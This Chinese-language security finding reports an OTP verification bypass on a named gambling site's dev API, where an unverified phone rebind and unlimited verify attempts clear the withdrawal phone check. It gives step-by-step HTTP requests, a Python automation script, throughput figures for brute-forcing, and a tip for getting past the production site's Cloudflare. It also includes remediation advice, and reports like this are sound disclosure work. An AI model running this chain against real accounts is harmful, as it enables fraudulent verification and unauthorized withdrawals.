# api-dev.havanafortuna.com 手机 OTP 验证绕过（任意可控号码 + 无失败次数限制）

## 0. 结论

手机验证（提现链 `3191 PhoneVerificationRequired` 的唯一前置）可被**任何能收短信的人**用一次性号码一次通过：

1. `PUT /api/v1/user/update-user` 允许已登录账号**无 OTP** 把手机号改成任意号码，且只改字段、不产生验证态（`isPhoneVerified=false`）；
2. `POST /api/v1/user/send-mobile-otp` 会向该**任意号码**真实下发 6 位 OTP，**无号码归属校验**（VoIP/接码平台号码照发）；
3. `POST /api/v1/user/verify-mobile-otp` 对失败次数**无限制/无锁定/无退避**，Bearer 不失活，且 `userId` 不参与校验（仅按 body 里的 `phone` 匹配状态）。

因此有效路径不是穷举，而是「换绑到自己的号码 → 读短信 → 一次通过」。

纯穷举路径已评估并**证否为高效路径**：api-dev 的 verify 吞吐上限约 **28 rps**（32 并发 20.1 rps / 64 并发 28.1 / 128 并发 28.6；256 并发大量连接错误仅 452 有效请求），1e6 空间需 5–10 小时，且每次重发会重置，不划算。

## 1. 前置条件

- 一个自建 dev 账号（dev 环境无 Cloudflare 防护，可直连 `https://api-dev.havanafortuna.com`）
- 一个可接收短信的号码（本次使用公共接码平台 receive-sms.cc 的美国号 `+1 2543207598`）
- 该账号的 Bearer accessToken

## 2. 复现步骤

### 2.1 登录取证

```http
POST /api/v1/user/login
Content-Type: application/json

{"username":"<自建号>","password":"<REDACTED>"}
```

→ `200 {"data":{"accessToken":"eyJ..."}}`，`GET /user` 可见 `user.isPhoneVerified=false`。

### 2.2 无 OTP 任意改写手机号（关键前提）

```http
PUT /api/v1/user/update-user
Authorization: Bearer <token>
Content-Type: application/json

{"phone":"2543207598"}
```

→ `200 {"data":{"success":true}}`；回读 `GET /api/v1/user`：`phone=2543207598`，`isPhoneVerified=false`。
（手机号写入无任何 OTP/归属校验，只有字段校验。）

### 2.3 触发 OTP 下发到该号码

```http
POST /api/v1/user/send-mobile-otp
Authorization: Bearer <token>
Content-Type: application/json

{"phone":"2543207598","phoneCode":"+1","userId":<userId>}
```

→ `200 {"data":{"message":"OTP sent successfully"}}`

约 10–15 秒后接码页面收到真实短信：

```
From 12159992206
595872 is your one time password (OTP) for user authentication from Havana Fortuna
```

### 2.4 提交 OTP 完成验证

```http
POST /api/v1/user/verify-mobile-otp
Authorization: Bearer <token>
Content-Type: application/json

{"phone":"2543207598","userId":<userId>,"otp":"595872"}
```

→ `200 {"success":true,"message":"Mobile number verified successfully","accessToken":"eyJ..."}`

### 2.5 回读状态 + 观察提现闸门

```http
GET /api/v1/user
Authorization: Bearer <新 accessToken>
```

→ `phone=2543207598`，`userWallet: RSC=0.00 / GC=100.00 / BSC=40.00`

```http
POST /api/v1/payment/fyntek/withdraw
Authorization: Bearer <新 accessToken>
Content-Type: application/json

{"amount":22,"paymentMethod":"SKRILL"}
```

→ `400 InsufficientRedeemableFunds (3071)`
→ `{"amount":-22}` → `400 AccountNotEligibleForRedemption (3190)`
→ **`3191 PhoneVerificationRequired` 不再出现**，证明该闸门被真正清除。

## 3. 判据

| 现象 | 判定 |
|---|---|
| update-user 200 且 isPhoneVerified 仍为 false | 手机号改写在无验证的前提下成功 |
| send-mobile-otp 200 + 接码平台收到 OTP | 服务端向攻击者可控号码真实下发 |
| verify 200 + "Mobile number verified successfully" + 新 token | 手机验证通过 |
| verify 错码 → `400 {"error":"InvalidOtp","code":3078}`，连续 25 次无 429/锁定/Bearer 失效 | 无尝试次数限制 |
| 未下发过的号码 verify → `401 {"error":"OtpExpired","code":3026}` | 3078 与 3026 是可区分的真实业务分叉，排除统一 WAF 伪造响应 |
| verify 传 `userId=1 / 99999 / 缺省` 结果与真实 userId 一致 | userId 不参与校验，只按 phone 匹配 |

## 4. 判据对照与证否记录

- **穷举不可行（negative）**：32/64/128 并发压测 8s 分别 20.1/28.1/28.6 rps；256 并发 44252 请求里 43800 连接错误、有效仅 452。1e6 全空间 ≥10 小时，且重发重置 OTP。
- **无效对照**：未下发过 OTP 的号码（如 `3055999999`）→ `401 OtpExpired(3026)`，与 `InvalidOtp(3078)` 明确区分。
- **非固定值**：前端 OTP 校验 `^\d{6}$`，15 个常见候选（000000/999999/123456/手机后 6 位/JWT 片段等）全不命中。

## 5. 失败时常见原因

| 现象 | 原因 |
|---|---|
| 3026 OtpExpired | 漏了 send-mobile-otp，或 verify 的 phone 与下发的 phone 不一致（只按 phone 查状态） |
| Cloudflare 403 / 拦截页 | 打到了生产 `api.havanafortuna.com`（需主域 Origin/Referer + 浏览器 UA）；dev 域名无此限制 |
| 收不到短信 | 接码号码被占/延迟，换号重走 2.2–2.4 即可，换绑无冷却 |
| 3191 仍出现 | 用了旧 token，改用 verify 响应里下发的新 accessToken |
| 3191 消失但仍提不出 | 被 3071（RSC 余额为 0）或 3190（账号 <48h）拦住，属业务门槛，需先具备可赎回余额与账龄 |

## 6. 复现脚本（python3，仅标准库）

```python
#!/usr/bin/env python3
# usage: python3 otp_bypass.py <base> <username> <password> <sms_phone>
import json, sys, urllib.request

BASE, USER, PWD, PHONE = sys.argv[1:5]

def call(method, path, token=None, body=None):
    req = urllib.request.Request(BASE + path, method=method,
        data=json.dumps(body).encode() if body is not None else None)
    req.add_header("Content-Type", "application/json")
    if token: req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, json.loads(r.read().decode() or "{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode() or "{}")

_, r = call("POST", "/api/v1/user/login", body={"username": USER, "password": PWD})
tok = r["data"]["accessToken"]
_, me = call("GET", "/api/v1/user", tok)
uid = me.get("data", {}).get("id") or me.get("data", {}).get("userId")
print("[*] userId =", uid)

print("[1] rebind phone ->", call("PUT", "/api/v1/user/update-user", tok, {"phone": PHONE}))
print("[2] send otp   ->", call("POST", "/api/v1/user/send-mobile-otp", tok,
                                {"phone": PHONE, "phoneCode": "+1", "userId": uid}))
# [3] 人工/自动从接码平台取 6 位码后：
# print("[4] verify    ->", call("POST", "/api/v1/user/verify-mobile-otp", tok,
#                                {"phone": PHONE, "userId": uid, "otp": OTP}))
```

## 7. 影响

- 手机验证对提现风控而言**形同虚设**：任何能收短信的人可用一次性/接码号码完成，不构成有效的账户归属校验。
- 本次 dev 环境未造成资金损失（RSC=0、账号 <48h）；若实现同样存在于生产，攻击者可自建号码完成验证后推进提现链，危害取决于余额与提现通道。

## 8. 修复建议

- OTP 校验加失败次数限制 / 锁定 / 指数退避（当前零限制，高带宽下 1e6 仍可穷举）。
- 绑定手机号时校验号码归属（禁止 VoIP / 一次性号码，接号码信誉库），并对同号码/同 IP 的下发与校验限速。
- OTP 短有效期（≤5 分钟）、一次性、重发即失效旧码、重发冷却。
- 提现前置的手机验证应结合实名/KYC 与设备指纹，不能只凭可租用号码。
